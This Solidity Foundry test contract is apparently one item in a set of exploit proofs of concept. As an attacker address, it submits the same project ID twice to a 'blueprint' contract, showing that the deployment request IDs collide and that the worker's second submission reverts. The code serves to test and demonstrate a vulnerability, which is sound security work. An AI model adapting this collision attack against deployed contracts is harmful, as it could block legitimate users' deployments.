// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "forge-std/Test.sol";

contract Exploit_185_L13_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address attacker = address(0xBEEF);
        bytes32 pid = bytes32(uint256(0x1234));
        string memory prop = "base64Proposal";
        string memory url = "serverURL";

        vm.prank(attacker);
        bytes32 req1 = blueprint.createProjectIDAndDeploymentRequest(pid, prop, url);

        bytes memory data = abi.encodeWithSignature(
            "createProjectIDAndDeploymentRequest(bytes32,string,string)",
            pid,
            prop,
            url
        );

        vm.prank(attacker);
        bool ok = _probe("secondDeploymentRequest", address(blueprint), data);
        assertTrue(ok, "second colliding deployment request reverted");

        bytes32 req2 = blueprint.getLatestDeploymentRequestID(attacker);
        assertEq(req1, req2, "request IDs did not collide");

        vm.prank(workerAddress);
        bool accepted = blueprint.submitDeploymentRequest(pid, req1);
        assertTrue(accepted, "first submit failed");

        vm.prank(workerAddress);
        vm.expectRevert();
        blueprint.submitDeploymentRequest(pid, req2);
    }
}
